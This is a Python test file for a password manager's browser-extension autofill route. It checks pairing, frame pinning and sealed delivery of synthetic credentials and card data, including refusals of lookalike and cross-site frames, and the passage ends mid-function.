"""Extension fill route: broker policy, pairing, popup selection and host framing.

A scripted fake extension answers the broker's frame, pin and fill requests the
way the real service worker does, from a synthetic tab model. Real-browser
coverage of the DOM checks is in test_extension_browser.py. Synthetic values only.
"""
from dataclasses import dataclass
import hashlib
import io
import json
import os
from pathlib import Path
import socket
import struct
import sys
import threading
import time
from types import SimpleNamespace
import zipfile

import pytest

from pykeepass.exceptions import CredentialsError
from akdbx import extension_host, extension_route as route
from akdbx.broker import Broker
from akdbx.browser_card import failure as card_failure
from akdbx.cards import FIELDS as CARD_FIELDS, MARKER as CARD_MARKER
from akdbx.identities import MARKER as IDENTITY_MARKER, property_key
from akdbx.protocol import MAX_MESSAGE, receive_message, send_message
from akdbx.reasons import refusal
from akdbx.target import failure, focus_failure
from test_broker import Entry, RecordingTyper, Vault

PASSWORD = 'Synthetic-only password 42!'
USERNAME = 'synthetic.user@example.test'
CARD = dict(name='Synthetic Holder', number='4111111111111111', month='09', year='2031', csc='123')
TOP = 'https://shop.example.com/checkout'
LOGIN = 'https://www.example.com/login'
STRIPE = 'https://js.stripe.com/v3/elements-inner-accessory-target-' + 'a' * 32 + '.html'
STRIPE_CARD_ELEMENT = ('https://js.stripe.com/v3/elements-inner-card-' + 'c' * 32 +
                       '.html#__shared_params__[version]=v3&componentName=card')


# The fake extension reports the shipped version, which the keys bind (0.4.0+).
BUILT = extension_host.built_version()  # What a current extension reports.
BOUND = b'/' + BUILT.encode()
# The same MAJOR.MINOR.PATCH with other contents.
OTHER_BUILD = route.EXTENSION_VERSION + '.' + str((int(BUILT.rsplit('.', 1)[1]) + 1) % 65536)


def new_key():
    """A synthetic extension ECDH key pair: private key and raw public point."""
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    private = ec.generate_private_key(ec.SECP256R1())
    return private, private.public_key().public_bytes(serialization.Encoding.X962,
                                                      serialization.PublicFormat.UncompressedPoint)


def unseal(private, raw, broker_raw, sealed, context):
    """Decrypt a sealed value the way background.js does."""
    import base64
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.kdf.hkdf import HKDF
    shared = private.exchange(ec.ECDH(), ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), broker_raw))
    key = HKDF(hashes.SHA256(), 32, salt=bytes(32), info=route.HKDF_INFO + BOUND + raw + broker_raw).derive(shared)
    decode = lambda text: base64.urlsafe_b64decode(text + '=' * (-len(text) % 4))
    return json.loads(AESGCM(key).decrypt(decode(sealed['iv']), decode(sealed['data']), context.encode()))


def seal_capture(private, raw, broker_raw, value, facts, context):
    """Seal a captured value to the broker the way background.js sealCapture does."""
    import base64
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.kdf.hkdf import HKDF
    shared = private.exchange(ec.ECDH(), ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), broker_raw))
    key = HKDF(hashes.SHA256(), 32, salt=bytes(32), info=route.CAPTURE_INFO + BOUND + raw + broker_raw).derive(shared)
    nonce = os.urandom(12)
    data = AESGCM(key).encrypt(nonce, json.dumps(dict(value=value, facts=facts)).encode(), context.encode())
    return dict(iv=route.b64url(nonce), data=route.b64url(data))


EXTENSION_PRIVATE, EXTENSION_PUBLIC = new_key()
KEY = route.b64url(EXTENSION_PUBLIC)


class CardEntry(Entry):
    def get_custom_property(self, key):
        return {CARD_MARKER: 'v1', **{field: CARD[k] for k, field in CARD_FIELDS.items()}}.get(key)


class IdentityEntry(Entry):
    _element = None

    def get_custom_property(self, key):
        return {IDENTITY_MARKER: 'v1', property_key('given-name'): 'Synthetic',
                property_key('postal-code'): '12345'}.get(key)


@dataclass
class Document:
    id: str
    url: str
    parent: str | None = None


class FakeExtension:
    """Answers broker calls like background.js, from a synthetic browser model."""

    def __init__(self, tabs):
        self.tabs = tabs          # tab id -> list[Document], first is the top document
        self.pins = {}
        self.filled = []
        self.calls = []
        self.fill_state = 'filled'
        self.secret = None         # What a read pin's element shows.
        self.read_reply = None     # Optional override of the read reply, for forgery tests.
        self.pin_reason = None     # A refusal reason the pin answers with, as background.js sends it.
        self.explain_reply = None  # What explainPin() answers for --explain.
        self.owner_origin = None   # The iframe src origin of an owner that the probe bound (ownedGuard).

    def chain(self, tab, document):
        documents = {d.id: d for d in self.tabs.get(tab, [])}
        found, chain = documents.get(document), []
        while found is not None:
            chain.insert(0, dict(document_id=found.id, url=found.url))
            found = documents.get(found.parent)
        return chain or None

    def handle(self, op, payload):
        self.calls.append(op)
        if op == 'frames':
            tabs = [dict(tab_id=t, frames=[dict(document_id=d.id, parent_document_id=d.parent, url=d.url,
                                                visible_fields=dict(password=1, text=1)) for d in docs])
                    for t, docs in self.tabs.items() if docs[0].url == payload['top_url']
                    and payload['tab_id'] in (None, t)]
            return dict(ok=True, tabs=tabs)
        if op == 'explain':
            reply = self.explain_reply if self.explain_reply is not None else dict(ok=False)
            if reply.get('ok') is True and 'chain' not in reply:  # explainPin() sends the browser's frame chain.
                reply = dict(reply, chain=self.chain(payload['tab_id'], payload['document_id']))
            return reply
        if op == 'pin':
            if self.pin_reason is not None:
                return dict(ok=False, reason=self.pin_reason)
            chain = self.chain(payload['tab_id'], payload['document_id'])
            if not chain or chain[0]['url'] != payload['top_url'] or payload['spec']['selector'] == '#missing':
                return dict(ok=False)
            pin_id = format(len(self.pins) + 1, '032x')
            self.pins[pin_id] = dict(kind=payload['kind'], spec=payload['spec'])
            if self.owner_origin is not None:
                return dict(ok=True, pin_id=pin_id, chain=chain, owner_origin=self.owner_origin)
            return dict(ok=True, pin_id=pin_id, chain=chain)
        if op == 'fill':
            if payload['pin_id'] not in self.pins or self.chain(payload['tab_id'], payload['document_id']) != payload['chain']:
                return dict(state='refused')
            stored = self.pins.pop(payload['pin_id'])
            sealed = unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, self.channel.broker_public_key, payload['sealed'],
                            'fill:' + payload['pin_id'])
            facts = sealed['facts']
            # The broker sealed exactly the facts of the pin it authorized.
            assert facts == dict(tab_id=payload['tab_id'], document_id=payload['document_id'], chain=payload['chain'],
                                 kind=payload['kind'], pin_id=payload['pin_id'], spec=stored['spec'],
                                 max_age_ms=payload['max_age_ms'])
            values = sealed['values']
            if self.fill_state == 'filled':
                self.filled.append(values)
            return dict(state=self.fill_state)
        if op == 'read':
            if payload['pin_id'] not in self.pins or self.chain(payload['tab_id'], payload['document_id']) != payload['chain']:
                return dict(state='refused')
            stored = self.pins.pop(payload['pin_id'])
            sealed = unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, self.channel.broker_public_key, payload['sealed'],
                            'read:' + payload['pin_id'])
            facts = sealed['facts']
            assert facts == dict(tab_id=payload['tab_id'], document_id=payload['document_id'], chain=payload['chain'],
                                 kind='read', pin_id=payload['pin_id'], spec=stored['spec'],
                                 max_age_ms=payload['max_age_ms']) and sealed['values'] == {}
            if self.read_reply is not None:
                return self.read_reply(payload)
            if self.secret is None:
                return dict(state='refused')
            bound = dict(tab_id=facts['tab_id'], document_id=facts['document_id'], chain=facts['chain'],
                         pin_id=facts['pin_id'])
            return dict(state='read', sealed=seal_capture(EXTENSION_PRIVATE, EXTENSION_PUBLIC,
                                                          self.channel.broker_public_key, self.secret, bound,
                                                          'capture:' + facts['pin_id']))
        if op == 'release':
            self.pins.pop(payload['pin_id'], None)
            return dict(ok=True)
        return dict(ok=False)


class FakeChannel(route.Channel):
    def __init__(self, hub, extension, browser='helium', version=BUILT):
        super().__init__(hub, None, browser, EXTENSION_PUBLIC, version)
        self.extension = extension
        extension.channel = self

    def send(self, message):
        pass

    def call(self, op, timeout, **payload):
        return self.extension.handle(op, payload)

    def notify(self, op, **payload):
        self.extension.handle(op, payload)


def make_broker(entries=None, *, locked=False, now=None):
    clock = (lambda: now[0]) if now is not None else None
    entries = entries if entries is not None else [Entry(username=USERNAME, password=PASSWORD, url=LOGIN)]
    options = dict(clock=clock) if clock else {}
    broker = Broker(None if locked else Vault(entries), RecordingTyper(), **options)
    broker.writes.public_base = 'https://unlock.example.test:9443'
    return broker


def attach(broker, tabs, *, paired=True):
    extension = FakeExtension(tabs)
    channel = FakeChannel(broker.extension, extension)
    broker.extension.channels[channel.id] = channel
    if paired:
        broker.extension.approved.append(channel.digest)
    return channel, extension


def search(broker, query=''):
    return broker.dispatch(dict(action='search', query=query))['entries'][0]['handle']


def pin_password(broker, channel, tab, document, top, **extra):
    request = dict(action='pin-password-target', password_protocol=1, page_id=f'{channel.id}.{tab}',
                   frame_id=document, top_url=top, selector='#password', mode='password', route='extension')
    request.update(extra)
    return broker.dispatch(request)


# ----- status and pairing -------------------------------------------------
def test_status_advertises_the_extension_route_without_a_connection():
    status = make_broker().dispatch(dict(action='ping'))
    assert status['extension_protocol'] == 1 and status['extension_delivery'] == route.DELIVERY
    assert status['fill_routes'] == ['cdp', 'extension']
    assert status['default_fill_route'] == ('extension' if sys.platform == 'darwin' else 'cdp')
    assert status['extension_connected'] is False and status['extension_paired'] is False
    assert status['extension_id'] == route.EXTENSION_ID and 'extension_pairing' not in status


def test_unpaired_channel_gets_no_pin_no_match_and_a_pairing_link():
    broker = make_broker()
    channel, extension = attach(broker, {7: [Document('TOP', LOGIN)]}, paired=False)
    status = broker.dispatch(dict(action='ping'))
    assert status['extension_connected'] is True and status['extension_paired'] is False
    [pairing] = status['extension_pairing']
    assert pairing['url'].startswith('https://unlock.example.test:9443/extension/pair?token=')
    assert len(pairing['code']) == 9 and pairing['code'][4] == '-'
    assert pin_password(broker, channel, 7, 'TOP', LOGIN) == failure()
    assert extension.calls == []
    match = broker.extension.popup(channel, dict(type='request', id='p1', op='match'))
    assert match['ok'] is False and 'paired' in match['error']


def test_pairing_approves_only_the_shown_key_once():
    broker = make_broker()
    channel, _ = attach(broker, {}, paired=False)
    info = broker.extension._pairing_info(channel.digest)
    token = info['url'].split('token=')[1]
    assert broker.extension.pairing_code(token) == info['code']
    assert broker.extension.pairing_code('wrong') is None
    assert broker.extension.approve(token) is True
    assert broker.extension.approve(token) is False  # One use.
    assert broker.dispatch(dict(action='ping'))['extension_paired'] is True


def test_pairing_expires(monkeypatch):
    now = [100.0]
    broker = make_broker(now=now)
    channel, _ = attach(broker, {}, paired=False)
    token = broker.extension._pairing_info(channel.digest)['url'].split('token=')[1]
    now[0] += route.PAIRING_TTL
    assert broker.extension.pairing_code(token) is None and broker.extension.approve(token) is False


# ----- agent route: passwords -----------------------------------------------
def test_frame_listing_has_the_cdp_shape_without_urls():
    broker = make_broker()
    channel, _ = attach(broker, {3: [Document('TOP', LOGIN), Document('AUTH', 'https://auth.example.com/x?code=1', 'TOP'),
                                     Document('EVIL', 'https://evil.example.net/login', 'TOP')]})
    listing = broker.dispatch(dict(action='list-password-frames', password_protocol=1, frame_protocol=1,
                                   top_url=LOGIN, route='extension'))
    assert listing['ok'] and listing['route'] == 'extension' and listing['page_id'] == channel.id + '.3'
    assert listing['main_frame_id'] == 'TOP' and 'code=1' not in json.dumps(listing)
    frames = {f['frame_id']: f for f in listing['frames']}
    assert frames['AUTH']['origin'] == 'https://auth.example.com' and frames['AUTH']['eligible'] is True
    assert frames['EVIL']['eligible'] is False and frames['EVIL']['visible_fields'] is None
    from akdbx.cli import _valid_frame_list
    assert _valid_frame_list(listing)


def test_explain_runs_the_password_checks_in_the_browser_and_arms_nothing():
    from akdbx import reasons
    broker = make_broker()
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    extension.explain_reply = dict(ok=True, reasons=['page-focus', 'token-off', 'field-disabled'])
    assert pin_password(broker, channel, 3, 'TOP', LOGIN, explain=True) == reasons.explained(
        ['page-focus', 'token-off', 'field-disabled'])
    assert extension.calls == ['explain'] and extension.pins == {} and broker.extension.pins == {}
    # Only codes from the table: anything else is not an answer.
    for reply in (dict(ok=True, reasons=['made-up']), dict(ok=True, reasons='token-off'),
                  dict(ok=True, reasons=[], pin_id='0' * 32), dict(ok=False)):
        extension.explain_reply = reply
        assert pin_password(broker, channel, 3, 'TOP', LOGIN, explain=True) == failure()
    assert broker.extension.pins == {}
    # An extension before 0.28.0 cannot explain: the answer says what to do.
    older = FakeExtension({3: [Document('TOP', LOGIN)]})
    old = FakeChannel(broker.extension, older, version='0.27.0')
    broker.extension.channels = {old.id: old}
    broker.extension.approved.append(old.digest)
    refused = pin_password(broker, old, 3, 'TOP', LOGIN, explain=True)
    assert refused['ok'] is False and '0.28.0' in refused['error'] and older.calls == []


@pytest.mark.parametrize('case, reasons_first', [
    ('child-without-origin', ['frame-changed']),
    ('cross-site-frame', ['frame-cross-site']),
    ('origin-mismatch', ['frame-changed']),
    ('same-site-frame', []),
])
def test_explain_applies_the_pin_frame_policy_to_the_browser_chain(case, reasons_first):
    """The frames the pin refuses (test_password_pin_refuses_a_destination_it_cannot_prove) are named in explain."""
    from akdbx import reasons
    broker = make_broker()
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN), Document('AUTH', 'https://auth.example.com/login', 'TOP'),
                                             Document('EVIL', 'https://evil.example.net/login', 'TOP')]})
    args = {
        'child-without-origin': dict(document='AUTH'),
        'cross-site-frame': dict(document='EVIL', frame_protocol=1, frame_origin='https://evil.example.net'),
        'origin-mismatch': dict(document='AUTH', frame_protocol=1, frame_origin='https://www.example.com'),
        'same-site-frame': dict(document='AUTH', frame_protocol=1, frame_origin='https://auth.example.com'),
    }[case]
    document = args.pop('document')
    extension.explain_reply = dict(ok=True, reasons=['token-off'])
    assert pin_password(broker, channel, 3, document, LOGIN, explain=True, **args) == reasons.explained(
        reasons_first + ['token-off'])
    assert extension.pins == {} and broker.extension.pins == {}
    # A chain that is not this document's is not an answer.
    extension.explain_reply = dict(ok=True, reasons=[], chain=[dict(document_id='TOP', url='https://other.example/')])
    assert pin_password(broker, channel, 3, document, LOGIN, explain=True, **args) == failure()


def test_main_frame_password_fill_reaches_only_the_pinned_element():
    broker = make_broker()
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    pin = pin_password(broker, channel, 3, 'TOP', LOGIN)
    assert pin == dict(ok=True, target=pin['target'], expires_in=30, target_delivery=route.DELIVERY)
    receipt = broker.dispatch(dict(action='fill', handle=search(broker), mode='password', target=pin['target'],
                                   target_protocol=1))
    assert receipt == dict(ok=True, filled='password', target_delivery=route.DELIVERY)
    assert extension.filled == [dict(mode='password', username='', password=PASSWORD)]
    assert PASSWORD not in json.dumps(receipt)
    # Single use: the same target never fills twice.
    again = broker.dispatch(dict(action='fill', handle=search(broker), mode='password', target=pin['target'],
                                 target_protocol=1))
    assert again['ok'] is False and len(extension.filled) == 1


def test_login_mode_fills_both_pinned_fields():
    broker = make_broker()
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    pin = pin_password(broker, channel, 3, 'TOP', LOGIN, mode='login', username_selector='#username')
    assert pin['ok']
    assert broker.dispatch(dict(action='fill', handle=search(broker), mode='login', target=pin['target'],
                                target_protocol=1))['ok']
    assert extension.filled == [dict(mode='login', username=USERNAME, password=PASSWORD)]


def test_wrong_origin_credential_is_refused_before_any_value_leaves():
    broker = make_broker([Entry(username=USERNAME, password=PASSWORD, url='https://other.example.org/')])
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    pin = pin_password(broker, channel, 3, 'TOP', LOGIN)
    assert broker.dispatch(dict(action='fill', handle=search(broker), mode='password', target=pin['target'],
                                target_protocol=1)) == failure()
    assert extension.filled == [] and 'fill' not in extension.calls


@pytest.mark.parametrize('case', ['wrong-top', 'child-without-origin', 'cross-site-frame', 'origin-mismatch',
                                  'missing-element', 'read-mode', 'bad-page', 'other-channel'])
def test_password_pin_refuses_a_destination_it_cannot_prove(case):
    broker = make_broker()
    tabs = {3: [Document('TOP', LOGIN), Document('AUTH', 'https://auth.example.com/login', 'TOP'),
                Document('EVIL', 'https://evil.example.net/login', 'TOP')]}
    channel, extension = attach(broker, tabs)
    args = {
        'wrong-top': dict(document='TOP', top='https://www.example.com/other'),
        'child-without-origin': dict(document='AUTH'),
        'cross-site-frame': dict(document='EVIL', frame_protocol=1, frame_origin='https://evil.example.net'),
        'origin-mismatch': dict(document='AUTH', frame_protocol=1, frame_origin='https://www.example.com'),
        'missing-element': dict(document='TOP', selector='#missing'),
        'read-mode': dict(document='TOP', mode='read'),
        'bad-page': dict(document='TOP', page_id='not-a-page'),
        'other-channel': dict(document='TOP', page_id='00000000.3'),
    }[case]
    document, top = args.pop('document'), args.pop('top', LOGIN)
    assert pin_password(broker, channel, 3, document, top, **args) == failure()
    assert not broker.extension.pins and not extension.pins  # Any element pinned was released.


def test_same_site_child_frame_fills_when_the_credential_origin_matches():
    broker = make_broker([Entry(username=USERNAME, password=PASSWORD, url='https://auth.example.com/')])
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN), Document('AUTH', 'https://auth.example.com/login', 'TOP')]})
    pin = pin_password(broker, channel, 3, 'AUTH', LOGIN, frame_protocol=1, frame_origin='https://auth.example.com')
    assert pin['ok'], pin
    assert broker.dispatch(dict(action='fill', handle=search(broker), mode='password', target=pin['target'],
                                target_protocol=1))['ok']
    assert extension.filled[0]['password'] == PASSWORD


def test_expired_pin_and_changed_frame_never_fill():
    now = [10.0]
    broker = make_broker(now=now)
    tabs = {3: [Document('TOP', LOGIN)]}
    channel, extension = attach(broker, tabs)
    pin = pin_password(broker, channel, 3, 'TOP', LOGIN)
    now[0] += route.TTL
    assert broker.dispatch(dict(action='fill', handle=search(broker), mode='password', target=pin['target'],
                                target_protocol=1, start_deadline=now[0] + 4)) == failure()
    pin = pin_password(broker, channel, 3, 'TOP', LOGIN)
    tabs[3][0] = Document('NEW', LOGIN)  # A navigation replaces the document.
    assert broker.dispatch(dict(action='fill', handle=search(broker), mode='password', target=pin['target'],
                                target_protocol=1, start_deadline=now[0] + 4)) == failure()
    assert extension.filled == []


def test_uncertain_browser_answer_is_reported_as_uncertain():
    broker = make_broker()
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    extension.fill_state = 'lost'
    pin = pin_password(broker, channel, 3, 'TOP', LOGIN)
    assert broker.dispatch(dict(action='fill', handle=search(broker), mode='password', target=pin['target'],
                                target_protocol=1)) == failure(True)


def test_default_route_extension_applies_to_requests_without_a_route():
    broker = Broker(Vault([Entry(username=USERNAME, password=PASSWORD, url=LOGIN)]), RecordingTyper(),
                    default_fill_route='extension')
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    request = dict(action='pin-password-target', password_protocol=1, page_id=f'{channel.id}.3', frame_id='TOP',
                   top_url=LOGIN, selector='#password', mode='password')
    assert broker.dispatch(request)['target_delivery'] == route.DELIVERY
    with pytest.raises(ValueError):
        Broker(None, RecordingTyper(), default_fill_route='keyboard')


# ----- agent route: cards and identities -------------------------------------
def card_pin(broker, channel, document, field='cc-number', **extra):
    request = dict(action='pin-card-target', card_protocol=1, page_id=f'{channel.id}.5', frame_id=document,
                   top_url=TOP, selector='#number', field=field, route='extension')
    request.update(extra)
    return broker.dispatch(request)


def fills_card_number(broker, channel, document, **extra):
    pin = card_pin(broker, channel, document, **extra)
    assert pin == dict(ok=True, target=pin['target'], expires_in=30, field='cc-number', card_delivery=route.DELIVERY)
    handle = broker.dispatch(dict(action='search-cards', card_protocol=1))['entries'][0]['handle']
    receipt = broker.dispatch(dict(action='fill-card', card_protocol=1, handle=handle, target=pin['target'],
                                   field='cc-number'))
    assert receipt == dict(ok=True, filled='cc-number', card_delivery=route.DELIVERY)


HABANERO = 'https://js.stripe.com/v3/elements-inner-habanero-' + 'b' * 32 + '.html'


def test_card_fills_the_merchant_site_and_listed_processor_frames():
    broker = make_broker([CardEntry()])
    tabs = {5: [Document('TOP', TOP), Document('SAME', 'https://shop.example.com/pay', 'TOP'),
                Document('STRIPE', STRIPE, 'SAME'), Document('CARD', STRIPE_CARD_ELEMENT, 'TOP'),
                Document('HABANERO', HABANERO, 'TOP'), Document('SITE', 'https://pay.example.com/card', 'TOP'),
                Document('ADYEN', 'https://checkoutshopper-live.adyen.com/securedFields.html', 'SAME')]}
    channel, extension = attach(broker, tabs)
    documents = ('TOP', 'SAME', 'STRIPE', 'CARD', 'HABANERO', 'SITE', 'ADYEN')
    for document in documents:
        fills_card_number(broker, channel, document)
    # With the frame URL, the broker checks the rule before it asks the extension.
    fills_card_number(broker, channel, 'HABANERO', frame_url=HABANERO)
    assert [v['value'] for v in extension.filled] == [CARD['number']] * (len(documents) + 1)
    assert all(set(p['spec']) == {'selector', 'field'} for p in extension.pins.values())


def test_a_card_frame_whose_probe_bound_owner_src_is_on_its_site_fills():
    """A hosted card page that moved inside its iframe to another host of its registrable domain."""
    broker = make_broker([CardEntry()])
    channel, extension = attach(broker, {5: [Document('TOP', TOP), Document('HABANERO', HABANERO, 'TOP')]})
    for origin in ('https://js.stripe.com', 'https://m.stripe.com'):
        extension.owner_origin = origin
        fills_card_number(broker, channel, 'HABANERO')
    # Another site, a public suffix's sibling, an insecure or a non-origin value: frame-owner, and the pin is released.
    for origin in ('https://js.stripe.com.evil.test', 'https://stripe.network', 'http://m.stripe.com',
                   'https://m.stripe.com/path', 'null', 7):
        extension.owner_origin = origin
        assert card_pin(broker, channel, 'HABANERO') == refusal('frame-owner', 'card fill'), origin
        assert not broker.extension.pins and not extension.pins and extension.calls[-1] == 'release'
    # A blob: src belongs to the document that holds the iframe, so it must have exactly that document's origin.
    page = route._origin(TOP)
    extension.owner_origin = 'blob:' + page
    fills_card_number(broker, channel, 'HABANERO')
    for origin in ('blob:https://js.stripe.com', 'blob:https://evil.example.net', 'blob:null', 'blob:', 'blob:blob:' + page,
                   'blob:' + page + '/', 'BLOB:' + page, page):
        extension.owner_origin = origin
        assert card_pin(broker, channel, 'HABANERO') == refusal('frame-owner', 'card fill'), origin
        assert not broker.extension.pins and not extension.pins and extension.calls[-1] == 'release'
    # The document that holds the iframe, not the top page.
    chain = [dict(url=url) for url in (TOP, 'https://pay.example.com/step', HABANERO)]
    assert route.owner_passes('blob:https://pay.example.com', chain) and not route.owner_passes('blob:' + page, chain)
    assert not route.owner_passes('blob:' + page, chain[:1]) and not route.owner_passes('https://js.stripe.com', chain[2:])
    assert route.owner_on_site('https://payments.example.co.uk', 'https://hpp.example.co.uk/s')
    assert not route.owner_on_site('https://a.co.uk', 'https://b.co.uk/s')


@pytest.mark.parametrize('case', ['foreign-frame', 'lookalike', 'processor-other-host', 'processor-under-foreign-parent',
                                  'site-under-foreign-parent', 'insecure-frame', 'asserted-url', 'listed-asserted-url',
                                  'old-processor-keys', 'old-extension', 'old-extension-asserted'])
def test_card_pin_refuses_frames_outside_the_rule(case):
    broker = make_broker([CardEntry()])
    tabs = {5: [Document('TOP', TOP), Document('FOREIGN', 'https://pay.attacker.example/frame', 'TOP'),
                Document('LOOK', HABANERO.replace('js.stripe.com', 'js.stripe.com.evil.test'), 'TOP'),
                Document('OTHERHOST', HABANERO.replace('js.stripe.com', 'm.stripe.network'), 'TOP'),
                Document('WRAP', 'https://ads.example.net/', 'TOP'), Document('DEEP', HABANERO, 'WRAP'),
                Document('DEEPSITE', 'https://pay.example.com/card', 'WRAP'),
                Document('HTTP', 'http://shop.example.com/pay', 'TOP'), Document('HABANERO', HABANERO, 'TOP')]}
    extension = FakeExtension(tabs)
    old = case.startswith('old-extension')
    channel = FakeChannel(broker.extension, extension, version='0.26.0.1' if old else BUILT)
    broker.extension.channels[channel.id] = channel
    broker.extension.approved.append(channel.digest)
    document, extra = {
        'foreign-frame': ('FOREIGN', {}),
        'lookalike': ('LOOK', {}),
        'processor-other-host': ('OTHERHOST', {}),
        'processor-under-foreign-parent': ('DEEP', {}),
        'site-under-foreign-parent': ('DEEPSITE', {}),
        'insecure-frame': ('HTTP', {}),
        'asserted-url': ('TOP', dict(frame_url=TOP + '?other')),
        'listed-asserted-url': ('FOREIGN', dict(frame_url=HABANERO)),
        'old-processor-keys': ('HABANERO', dict(processor='stripe', processor_protocol=1)),
        'old-extension': ('HABANERO', {}),
        'old-extension-asserted': ('HABANERO', dict(frame_url=HABANERO)),
    }[case]
    # A frame chain outside the rule names the CDP route's reason (fill extension 0.29.0); a request of
    # another shape and an old extension stay generic.
    reason = {'foreign-frame': 'frame-not-processor', 'lookalike': 'frame-not-processor',
              'processor-other-host': 'frame-not-processor', 'processor-under-foreign-parent': 'frame-cross-site',
              'site-under-foreign-parent': 'frame-cross-site', 'insecure-frame': 'page-insecure',
              'asserted-url': 'frame-changed', 'listed-asserted-url': 'frame-changed'}.get(case)
    assert card_pin(broker, channel, document, **extra) == (refusal(reason, 'card fill') if reason else card_failure())
    assert not broker.extension.pins and not extension.pins
    if case in ('old-processor-keys', 'old-extension-asserted'):
        assert 'pin' not in extension.calls  # Refused before the extension is asked.


STEP = 'https://pay.example.com/step'
# Frames between the top page and the card frame (inner frame last), and the reason of the refusal.
BETWEEN = {
    'merchant-site': ([STEP], None),
    'moved-merchant-site': ([STEP, 'https://shop.example.com/pay', 'https://www.example.com/last'], None),
    'other-site': (['https://ads.example.net/'], 'frame-cross-site'),
    'other-site-above': (['https://ads.example.net/', STEP], 'frame-cross-site'),
    'lookalike': (['https://shop.example.com.evil.test/'], 'frame-cross-site'),
    'insecure': (['http://pay.example.com/step'], 'page-insecure'),
    'opaque': (['about:blank'], ''),  # Not a URL of a page: refused without a reason.
}


def below(top, between, leaf):
    documents = [Document('TOP', top)]
    for i, url in enumerate((*between, leaf)):
        documents.append(Document('CARD' if i == len(between) else f'STEP{i}', url, documents[-1].id))
    return documents


@pytest.mark.parametrize('case', BETWEEN)
def test_a_processor_frame_takes_a_card_only_below_frames_of_the_merchant_site(case):
    between, reason = BETWEEN[case]
    broker = make_broker([CardEntry()])
    channel, extension = attach(broker, {5: below(TOP, between, HABANERO)})
    chain = extension.chain(5, 'CARD')
    match = popup(broker, channel, 'match', kind='card', **facts('CARD', top=TOP, chain=chain, tab=5))
    if reason is None:
        fills_card_number(broker, channel, 'CARD')
        fills_card_number(broker, channel, 'CARD', frame_url=HABANERO)
        assert match['ok'] is True
    else:
        assert card_pin(broker, channel, 'CARD') == (refusal(reason, 'card fill') if reason else card_failure())
        assert not broker.extension.pins and not extension.pins and not extension.filled
        assert match['ok'] is False


def test_two_customers_of_a_hosting_domain_are_two_sites():
    """github.io and co.uk are public suffixes: no name below them is the site of its neighbour."""
    broker = make_broker([CardEntry()])
    for top, step in (('https://one.github.io/checkout', 'https://two.github.io/step'),
                      ('https://one.co.uk/checkout', 'https://two.co.uk/step'),
                      ('https://192.0.2.7/checkout', 'https://192.0.2.8/step')):
        channel, extension = attach(broker, {5: below(top, [step], HABANERO)})
        assert card_pin(broker, channel, 'CARD', top_url=top) == refusal('frame-cross-site', 'card fill'), top
        assert not broker.extension.pins and not extension.pins


def test_a_card_frame_of_the_merchant_site_below_a_frame_of_its_site():
    broker = make_broker([CardEntry()])
    channel, extension = attach(broker, {5: below(TOP, [STEP], 'https://cards.example.com/form')})
    fills_card_number(broker, channel, 'CARD')
    # No origin on the way back to the top page's own origin has a guard for this frame.
    channel, extension = attach(broker, {5: below(TOP, [STEP], 'https://shop.example.com/form')})
    assert card_pin(broker, channel, 'CARD') == refusal('frame-cross-site', 'card fill')


@pytest.mark.parametrize('version,fills', [('0.33.0.7', False), (BUILT, True)])
def test_only_an_extension_that_proves_the_frames_between_gets_the_pin(version, fills):
    broker = make_broker([CardEntry(), IdentityEntry(title='Home')])
    channel, extension = attach(broker, {5: [*below(TOP, [STEP], HABANERO), Document('DIRECT', HABANERO, 'TOP')]})
    channel.version = version
    address = dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5', frame_id='CARD',
                   top_url=TOP, frame_url=HABANERO, selector='#given', field='given-name', route='extension',
                   address_processor=True)
    assert card_pin(broker, channel, 'CARD')['ok'] is fills
    assert broker.dispatch(address)['ok'] is fills
    assert len(extension.pins) == len(broker.extension.pins) == (2 if fills else 0)
    fills_card_number(broker, channel, 'DIRECT')  # Either one proves an <iframe> of the top page.


@pytest.mark.parametrize('change', ['document', 'url', 'site', 'gone', 'added'])
def test_a_frame_between_that_changes_after_the_pin_gets_no_card(change):
    broker = make_broker([CardEntry()])
    tabs = {5: below(TOP, [STEP], HABANERO)}
    channel, extension = attach(broker, tabs)
    pin = card_pin(broker, channel, 'CARD')
    assert pin['ok']
    top, step, card = tabs[5]
    tabs[5] = {
        'document': [top, Document('NEW', STEP, 'TOP'), Document('CARD', HABANERO, 'NEW')],
        'url': [top, Document(step.id, STEP + '?other', 'TOP'), card],
        'site': [top, Document(step.id, 'https://ads.example.net/', 'TOP'), card],
        'gone': [top, Document('CARD', HABANERO, 'TOP')],
        'added': [top, step, Document('STEP1', STEP, step.id), Document('CARD', HABANERO, 'STEP1')],
    }[change]
    handle = broker.dispatch(dict(action='search-cards', card_protocol=1))['entries'][0]['handle']
    receipt = broker.dispatch(dict(action='fill-card', card_protocol=1, handle=handle, target=pin['target'],
                                   field='cc-number'))
    assert receipt == card_failure() and not extension.filled and not broker.extension.pins


AMAZON_TOP = 'https://www.amazon.co.uk/checkout/p/p-1/pay?pipelineType=Chewbacca&cartItemCount=1'
AMAZON_FRAME = 'https://apx-security.amazon.co.uk/cpe/pm/register?widgetInstanceId=w-1'


def amazon_pin(broker, channel, document, field='cc-number', **extra):
    return card_pin(broker, channel, document, field, **dict(top_url=AMAZON_TOP, **extra))


def test_amazon_card_frame_is_the_merchant_site_on_the_pin_route_and_the_popup():
    broker = make_broker([CardEntry()])
